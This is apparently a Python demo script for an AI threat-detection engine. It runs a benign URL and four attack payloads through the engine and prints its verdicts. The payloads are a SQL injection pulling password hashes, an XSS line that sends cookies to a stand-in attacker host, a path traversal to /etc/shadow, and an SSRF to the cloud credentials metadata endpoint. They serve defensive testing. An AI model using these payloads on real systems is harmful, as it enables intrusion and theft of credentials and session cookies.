#!/usr/bin/env python3
"""
ROCm-Sentinel AI: Live Threat Detection Demonstration
"""

from rocm_sentinel.engine import SentinelInferenceEngine

def main():
    test_cases = [
        ("Benign Query", "https://api.example.com/v1/products?category=electronics&sort=asc"),
        ("SQL Injection", "UNION SELECT null, username, password_hash FROM auth_users WHERE '1'='1"),
        ("Cross-Site Scripting", "<script>fetch('https://c2.attacker.internal/steal?c='+document.cookie)</script>"),
        ("Path Traversal", "../../../../../../../etc/shadow"),
        ("SSRF Attempt", "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin-role"),
    ]

    print("=" * 80)
    print("ROCm-Sentinel: Deep Learning Threat Analysis Demo")
    print("=" * 80)

    engine = SentinelInferenceEngine()
    print(f"Compute Engine: {engine.accelerator.config.device_name}")
    print(f"AMD ROCm Active: {engine.accelerator.config.is_rocm}")
    print("-" * 80)

    for desc, payload in test_cases:
        res = engine.inspect_payload(payload)
        status = "[THREAT DETECTED]" if res["threat_detected"] else "[CLEAN]"
        print(f"Test Case: {desc}")
        print(f"Payload  : {payload}")
        print(f"Result   : {status} => Class: {res['classification'].upper()} (Confidence: {res['confidence_score']:.2%})")
        print("-" * 80)

if __name__ == "__main__":
    main()
